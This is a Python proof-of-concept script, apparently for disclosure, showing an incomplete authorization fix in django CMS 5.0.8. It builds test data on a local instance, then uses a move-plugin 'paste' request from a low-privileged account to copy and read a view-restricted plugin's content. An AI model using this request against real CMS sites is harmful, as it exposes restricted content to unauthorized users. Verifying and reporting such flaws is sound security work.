#!/usr/bin/env python3
"""Proof: django CMS 5.0.8 - incomplete fix for GHSA-4xfr-4p46-gc6p.
The fix added source-side checks to copy_plugins (clipboard copy). The "paste"
branch of move_plugin (move_a_copy=true) still accepts ANY plugin_id as source and
only checks the target placeholder. Pasting into one's own clipboard copies
a plugin from a page the user may not edit or see, and the response renders its content."""
import sys, re, uuid, html, urllib.request, urllib.parse, urllib.error, http.cookiejar

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8000").rstrip("/")
ADMIN_PW = "Local-test-only-0001!"

def fail(msg):
    print("FAIL:", msg); print("PROOF: FAILED"); sys.exit(1)

class Session:
    def __init__(self):
        self.cj = http.cookiejar.CookieJar()
        self.op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj))
    def csrf(self):
        return next((c.value for c in self.cj if c.name == "csrftoken"), "")
    def req(self, path, data=None):
        h = {"Referer": BASE + path, "X-CSRFToken": self.csrf()}
        body = urllib.parse.urlencode(data, doseq=True).encode() if data is not None else None
        try:
            r = self.op.open(urllib.request.Request(BASE + path, body, h), timeout=60)
            return r.status, r.read().decode("utf8", "replace"), r.geturl()
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf8", "replace"), e.geturl()
    def login(self, user, pw):
        self.req("/en/admin/login/")
        self.req("/en/admin/login/?next=/en/admin/", {"username": user, "password": pw, "next": "/en/admin/"})
        st, b, _ = self.req("/en/admin/")
        return st == 200 and "logout" in b.lower()

def inputs(form_html):
    vals = {}
    for m in re.finditer(r'<input\b[^>]*>', form_html):
        tag = m.group(0)
        n = re.search(r'name="([^"]+)"', tag); v = re.search(r'value="([^"]*)"', tag)
        if n: vals[n.group(1)] = html.unescape(v.group(1)) if v else ""
    return vals

tag = uuid.uuid4().hex[:8]
SECRET = "SECRET-%s-board-only" % tag
ATT, ATT_PW = "att_%s" % tag, "Att-pw-%s-Xq9!" % tag

# ---------- setup (as superuser, only to create test data) ----------
adm = Session()
if not adm.login("siteadmin", ADMIN_PW): fail("cannot log in as siteadmin for setup")

# 1) low-privileged staff user: is_staff + notes.add_note only. No page permissions at all.
st, b, url = adm.req("/en/admin/auth/user/add/", {"username": ATT, "usable_password": "true",
                                                  "password1": ATT_PW, "password2": ATT_PW, "_continue": "1"})
m = re.search(r"/auth/user/(\d+)/change/", url)
if not m: fail("user creation failed (%s)" % st)
uid = m.group(1)
st, b, _ = adm.req("/en/admin/auth/user/%s/change/" % uid)
perm = re.search(r'<option value="(\d+)"[^>]*>[^<]*Can add note</option>', b)
if not perm: fail("could not find 'Can add note' permission")
iv = inputs(b)
data = {k: iv.get(k, "") for k in ("username", "first_name", "last_name", "email", "date_joined_0",
        "date_joined_1", "initial-date_joined_0", "initial-date_joined_1", "last_login_0", "last_login_1")}
data.update({"is_active": "on", "is_staff": "on", "user_permissions": [perm.group(1)], "_save": "1"})
st, b, url = adm.req("/en/admin/auth/user/%s/change/" % uid, data)
if "errornote" in b or "errorlist" in b: fail("user change form rejected")

# 2) a page holding secret content; only superusers may edit it (attacker has no page permission)
slug = "secret-%s" % tag
st, b, url = adm.req("/en/admin/cms/pagecontent/add/?language=en",
                     {"title": "Secret " + tag, "slug": slug, "_save": "1"})
st, b, _ = adm.req("/en/%s/?toolbar_on" % slug)
m = re.search(r"/admin/cms/placeholder/object/(\d+)/edit/(\d+)/", b)
if not m: fail("page creation failed")
ct, pc = m.groups()
st, b, _ = adm.req("/en/admin/cms/placeholder/object/%s/structure/%s/" % (ct, pc))
ph = re.search(r"cms-placeholder-(\d+)", b)
if not ph: fail("no placeholder on secret page")
ph = ph.group(1)
# view-restrict the page: grant can_view to siteadmin only (as the seed does for "Board minutes")
st, b, _ = adm.req("/en/admin/cms/placeholder/object/%s/edit/%s/" % (ct, pc))
m = re.search(r"/admin/cms/page/(\d+)/advanced-settings/", b)
if not m: fail("page id not found")
page_id = m.group(1)
st, b, _ = adm.req("/en/admin/cms/page/%s/advanced-settings/" % page_id)
sa = re.search(r'<option value="(\d+)">siteadmin</option>', b)
if not sa: fail("siteadmin option not found")
data = {"csrfmiddlewaretoken": adm.csrf(), "_save": "1",
        "pagepermission_set-TOTAL_FORMS": "1", "pagepermission_set-INITIAL_FORMS": "0",
        "pagepermission_set-MIN_NUM_FORMS": "0", "pagepermission_set-MAX_NUM_FORMS": "1000",
        "pagepermission_set-0-page": page_id, "pagepermission_set-0-user": sa.group(1),
        "pagepermission_set-0-grant_on": "5", "pagepermission_set-0-can_view": "True",
        "pagepermission_set-2-TOTAL_FORMS": "0", "pagepermission_set-2-INITIAL_FORMS": "0",
        "pagepermission_set-2-MIN_NUM_FORMS": "0", "pagepermission_set-2-MAX_NUM_FORMS": "1000"}
st, b, _ = adm.req("/en/admin/cms/page/%s/advanced-settings/" % page_id, data)
if "errorlist" in b or "errornote" in b: fail("could not set view restriction")
q = "?placeholder_id=%s&plugin_type=NotePlugin&plugin_language=en&plugin_position=1" % ph
adm.req("/en/admin/cms/placeholder/add-plugin/" + q)
st, b, _ = adm.req("/en/admin/cms/placeholder/add-plugin/" + q, {"body": SECRET})
st, b, _ = adm.req("/en/admin/cms/placeholder/object/%s/structure/%s/" % (ct, pc))
if SECRET not in b: fail("could not add secret plugin")
plugin_id = re.findall(r"cms-plugin-(\d+)", b)[-1]
# a public page with no restrictions, only used to load the attacker's toolbar (clipboard id)
pub = "public-%s" % tag
adm.req("/en/admin/cms/pagecontent/add/?language=en", {"title": "Public " + tag, "slug": pub, "_save": "1"})
st, b, _ = adm.req("/en/%s/?toolbar_on" % pub)
m2 = re.search(r"/admin/cms/placeholder/object/(\d+)/edit/(\d+)/", b)
pub_paths = ["/en/%s/?toolbar_on" % pub] + (["/en/admin/cms/placeholder/object/%s/edit/%s/" % m2.groups(),
             "/en/admin/cms/placeholder/object/%s/preview/%s/" % m2.groups()] if m2 else [])
print("setup: user %s, placeholder %s, secret plugin %s" % (ATT, ph, plugin_id))

# ---------- attacker ----------
att = Session()
if not att.login(ATT, ATT_PW): fail("attacker login failed")
clip = None
for p in pub_paths:
    st, b, _ = att.req(p)
    m = re.search(r'"clipboard":\s*\{\s*"id":\s*"(\d+)"', b)
    if m: clip = m.group(1); break
if not clip: fail("could not find attacker clipboard id")
print("attacker clipboard placeholder:", clip)

# Controls: the permission rules deny the attacker access to the secret plugin.
st1, b1, _ = att.req("/en/admin/cms/placeholder/edit-plugin/%s/" % plugin_id)
st2, b2, _ = att.req("/en/admin/cms/placeholder/copy-plugins/", {
    "source_language": "en", "source_placeholder_id": ph, "source_plugin_id": plugin_id,
    "target_language": "en", "target_placeholder_id": clip})
st3, b3, _ = att.req("/en/admin/cms/placeholder/object/%s/structure/%s/" % (ct, pc))
st4, b4, _ = att.req("/en/%s/" % slug)
print("control frontend view of secret page:", st4)
if st4 == 200 or SECRET in b4: fail("control: attacker can view the page directly")
print("control edit-plugin:", st1, "| control copy-plugins->clipboard (the fixed path):", st2,
      "| control structure:", st3)
if st1 != 403 or st2 != 403 or st3 == 200 or SECRET in b1 + b2 + b3:
    fail("control did not hold; permission rule not in force")

# Gap: move-plugin with move_a_copy (paste) from the restricted plugin into own clipboard
st, b, _ = att.req("/en/admin/cms/placeholder/move-plugin/", {
    "plugin_id": plugin_id, "placeholder_id": clip, "target_language": "en",
    "target_position": "1", "move_a_copy": "true"})
print("gap move-plugin move_a_copy -> clipboard:", st)
if st == 200 and SECRET in b:
    print("leaked content:", SECRET)
    print("PROOF: OK"); sys.exit(0)
fail("paste path denied or no content leaked")
